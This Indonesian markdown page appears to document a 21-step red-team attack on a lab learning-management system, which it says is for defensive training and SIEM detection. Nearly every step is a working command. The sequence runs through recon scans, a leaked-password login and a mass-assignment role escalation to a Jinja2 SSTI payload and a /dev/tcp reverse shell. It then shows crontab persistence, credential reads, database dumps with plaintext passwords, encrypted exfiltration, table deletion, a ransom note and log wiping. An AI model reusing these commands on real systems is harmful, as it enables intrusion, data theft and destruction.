# 03 — Sudut Pandang Penyerang (Red Team): 21 Langkah Cyber Kill Chain

Versi web interaktif (lengkap dengan checklist progres dan tombol Copy): **[03-redteam.html](03-redteam.html)**.

> **Lingkungan Lab Terisolasi:** Seluruh rangkaian 21 langkah di bawah didokumentasikan dari simulasi terkontrol pada lab SkyLearn LMS (`INC-20261214-001`) menggunakan data sintetis untuk keperluan pembelajaran pertahanan siber dan sinkronisasi deteksi SIEM.

Navigasi: [00 Arsitektur](00-arsitektur.md) · [01 LMS-VM](01-infra-lms-vm.md) · [02 DB-VM](02-infra-db-vm.md) · **03 Red Team** · [04 SOC / Blue Team](04-soc.md) · [05 Total Per Langkah](05-total.md)

## Fase 1 — Reconnaissance & Information Disclosure (Langkah 01–06)
Pemindaian layanan publik, identifikasi teknologi Frappe/Jinja2, enumerasi direktori & endpoint API, hingga penemuan kebocoran kredensial bawaan pada get_lms_settings (CWE-200).

### Langkah 01 — Port Scanning (Nmap)
- **Tujuan:** Memindai port terbuka dan versi layanan pada server target LMS
```text
nmap -sV -sC 10.10.206.21
```
![Bukti Langkah 01](assets/results/s01-attack-1.png)

### Langkah 02 — Technology Fingerprinting (WhatWeb)
- **Tujuan:** Mengidentifikasi teknologi web server, framework, dan header aplikasi
```text
whatweb -v http://10.10.206.21
```
![Bukti Langkah 02](assets/results/s02-attack-1.png)

### Langkah 03 — Web Vulnerability Scanning (Nikto)
- **Tujuan:** Memindai kerentanan web, misconfig, dan file sensitif pada server
```text
nikto -h http://10.10.206.21
```
![Bukti Langkah 03](assets/results/s03-attack-1.png)

### Langkah 04 — Directory Brute-Force (Gobuster)
- **Tujuan:** Menemukan direktori dan path tersembunyi pada web LMS
```text
gobuster dir -u http://10.10.206.21 -w /usr/share/wordlists/dirb/common.txt
```
![Bukti Langkah 04](assets/results/s04-attack-1.png)

### Langkah 05 — API Endpoint Enumeration (ffuf)
- **Tujuan:** Mengenumerasi endpoint API internal Frappe LMS yang dapat diakses
```text
ffuf -u http://10.10.206.21/api/method/lms.lms.api.FUZZ -w lms_methods.txt
```
![Bukti Langkah 05](assets/results/s05-attack-1.png)

### Langkah 06 — Information Disclosure (Kebocoran Endpoint API LMS)
- **Tujuan:** Mengambil default password dan format akun mahasiswa tanpa autentikasi (CWE-200)
```text
curl -s http://10.10.206.21/api/method/lms.lms.api.get_lms_settings
```
![Bukti Langkah 06](assets/results/s06-attack-1.png)

## Fase 2 & 3 — Initial Access via Leaked Credentials (Langkah 07)
Pemanfaatan format akun mahasiswa dan default password yang bocor pada Fase 1 untuk masuk secara sah ke portal SkyLearn LMS.

### Langkah 07 — Initial Access - Login Akun Mahasiswa (Kredensial Bocor)
- **Tujuan:** Masuk ke portal LMS memakai kredensial default yang bocor dari Fase 1
```text
POST http://10.10.206.21/api/method/login (adi.fajarwati220696@student.univ-xyz.ac.id / Mahasiswa123!)
```
![Bukti Langkah 07](assets/results/s07-attack-1.png)
![Bukti Langkah 07](assets/results/s07-attack-2.png)

## Fase 4A — Privilege Escalation: Broken Access Control (Langkah 08)
Penyalahgunaan kelemahan Mass Assignment pada endpoint update_profile_settings dengan menyisipkan atribut roles untuk menaikkan hak akses akun mahasiswa menjadi Instructor (CWE-285).

### Langkah 08 — Broken Access Control / BAC (Mass Assignment & Role Escalation)
- **Tujuan:** Menaikkan hak akses akun Mahasiswa menjadi Instructor via injeksi field roles (CWE-285)
```text
fetch("http://10.10.206.21/api/method/lms.lms.api.update_profile_settings", {method:"POST", body:'{"settings":"{\"roles\":[\"Instructor\"]}"}'})
```
![Bukti Langkah 08](assets/results/s08-attack-1.png)
![Bukti Langkah 08](assets/results/s08-attack-2.png)

## Fase 4B — Exploitation: Jinja2 SSTI pada Laporan PDF & Reverse Shell (Langkah 09–10)
Menggunakan hak akses Instructor untuk membuka fitur Laporan Akademik (save_report_draft & generate_pdf_report) yang merender template Jinja2 tanpa sandbox (CVE-2019-8341) hingga memperoleh sesi shell interaktif pada container LMS.

### Langkah 09 — Server-Side Template Injection / SSTI (Jinja2)
- **Tujuan:** Mengeksekusi kode Python arbitrer di server melalui template Jinja2 tanpa sanitasi (CVE-2019-8341)
```text
Payload {{7*7}} & {% set x=self._TemplateReference__context...Popen(...) %} di Laporan Akademik (Generate PDF)
```
![Bukti Langkah 09](assets/results/s09-attack-1.png)

### Langkah 10 — Reverse Shell & Remote Code Execution (RCE)
- **Tujuan:** Membuka sesi shell interaktif dari container LMS ke mesin penyerang (Kali)
```text
bash -i >& /dev/tcp/10.10.0.5/4444 0>&1
```
![Bukti Langkah 10](assets/results/s10-attack-1.png)

## Fase 5 — Post-Exploitation, Credential Harvesting & Persistence (Langkah 11–13)
Enumerasi lingkungan internal container, pembacaan kredensial plaintext MariaDB & PostgreSQL dari sites/lms.localhost/site_config.json (CWE-312), serta pemasangan persistensi jadwal crontab.

### Langkah 11 — Post-Exploitation System Enumeration (Internal Recon)
- **Tujuan:** Mengetahui identitas user, hak akses, hostname, dan lingkungan container target
```text
whoami; id; hostname; uname -a
```
![Bukti Langkah 11](assets/results/s11-attack-1.png)

### Langkah 12 — Credential Harvesting (Pembacaan site_config.json)
- **Tujuan:** Mencuri kredensial MariaDB, PostgreSQL, dan secret key dalam bentuk plaintext (CWE-312)
```text
cat ~/frappe-bench/sites/lms.localhost/site_config.json
```
![Bukti Langkah 12](assets/results/s12-attack-1.png)

### Langkah 13 — Persistence via Crontab
- **Tujuan:** Mempertahankan akses reverse shell secara otomatis setiap menit jika koneksi terputus
```text
echo "* * * * * bash -i >& /dev/tcp/10.10.0.5/4444 0>&1" | crontab -
```
![Bukti Langkah 13](assets/results/s13-attack-1.png)

## Fase 6 — Lateral Movement & Dual Database Collection (Langkah 14–15)
Ekstraksi tabel akun tabUser/__Auth pada MariaDB internal diikuti pivot jaringan menuju DB-VM PostgreSQL (10.10.0.3) untuk mendump database akademik skylearn_corp (CWE-284).

### Langkah 14 — MariaDB Enumeration & Credential Dump (tabUser / __Auth)
- **Tujuan:** Mengenumerasi tabel internal Frappe serta mengambil data akun dan hash password user
```text
mysql -h mariadb -u _52200cc50a88a5e9 -pLpjhd1ntrNjRN28e _52200cc50a88a5e9 -e "SHOW TABLES; SELECT name, email FROM tabUser; SELECT * FROM __Auth;"
```
![Bukti Langkah 14](assets/results/s14-attack-1.png)
![Bukti Langkah 14](assets/results/s14-attack-2.png)

### Langkah 15 — Lateral Movement & Dump PostgreSQL SkyLearn (10.10.0.3)
- **Tujuan:** Berpindah ke server database akademik (10.10.0.3) dan mendump 5.000 data mahasiswa & 30.000 nilai (CWE-284)
```text
PGPASSWORD='SkyL3arn@ppP4ss' psql -h 10.10.0.3 -U skylearn_app -d skylearn_corp -c "\dt" && pg_dump -h 10.10.0.3 -U skylearn_app skylearn_corp > /tmp/loot_skylearn_full.sql
```
![Bukti Langkah 15](assets/results/s15-attack-1.png)
![Bukti Langkah 15](assets/results/s15-attack-2.png)

## Fase 7 — Actions on Objectives: Exfiltration, Destruction & Cover Tracks (Langkah 16–21)
Pengarsipan hasil dump di /tmp, enkripsi arsip dengan OpenSSL AES-256, eksfiltrasi keluar ke port 5555, penghapusan tabel database (penyebab kegagalan login pukul 14:05 WIB), penulisan pesan tebusan simulasi, dan penghapusan jejak lokal.

### Langkah 16 — Data Staging & Archiving di /tmp
- **Tujuan:** Mengumpulkan dan mengarsipkan seluruh hasil dump database sebelum dienkripsi & dieksfiltrasi
```text
tar czf /tmp/loot_all.tar.gz -C /tmp loot_mariadb.txt loot_skylearn_full.sql loot_mahasiswa.csv loot_nilai.csv loot_dosen.csv
```
![Bukti Langkah 16](assets/results/s16-attack-1.png)

### Langkah 17 — Simulasi Ransomware - Enkripsi Data (OpenSSL AES-256)
- **Tujuan:** Mengenkripsi arsip data hasil curian sebagai bagian dari simulasi ransomware
```text
openssl enc -aes-256-cbc -salt -pbkdf2 -in /tmp/loot_all.tar.gz -out /tmp/loot_encrypted.bin -pass pass:Str0ngP@ssw0rd2026
```
![Bukti Langkah 17](assets/results/s17-attack-1.png)

### Langkah 18 — Data Exfiltration (Eksfiltrasi Data Terenkripsi)
- **Tujuan:** Mengirimkan file hasil dump terenkripsi keluar dari container LMS ke mesin penyerang
```text
cat /tmp/loot_encrypted.bin > /dev/tcp/10.10.0.5/5555
```
![Bukti Langkah 18](assets/results/s18-attack-1.png)

### Langkah 19 — Database Destruction (TRUNCATE PostgreSQL & DELETE MariaDB)
- **Tujuan:** Menghapus seluruh data akademik di PostgreSQL dan seluruh akun user LMS di MariaDB
```text
TRUNCATE mahasiswa, nilai_akademik, dosen CASCADE; / DELETE FROM tabUser WHERE name != 'Administrator';
```
![Bukti Langkah 19](assets/results/s19-attack-1.png)

### Langkah 20 — Pembuatan Ransom Note (RANSOM_NOTE.txt)
- **Tujuan:** Meninggalkan pesan tebusan RANSOM_NOTE.txt pada direktori situs lms.localhost / /tmp
```text
cat > /tmp/RANSOM_NOTE.txt <<'EOF' ... YOUR DATA HAS BEEN ENCRYPTED ... EOF
```
![Bukti Langkah 20](assets/results/s20-attack-1.png)

### Langkah 21 — Anti-Forensics / Cover Tracks (Hapus Jejak & Log)
- **Tujuan:** Menghapus riwayat perintah shell, mengosongkan log aplikasi, menghapus file sementara, dan mencabut cron
```text
history -c; export HISTFILE=/dev/null; > ~/frappe-bench/logs/worker.log; rm -f /tmp/loot_*; crontab -r
```
![Bukti Langkah 21](assets/results/s21-attack-1.png)
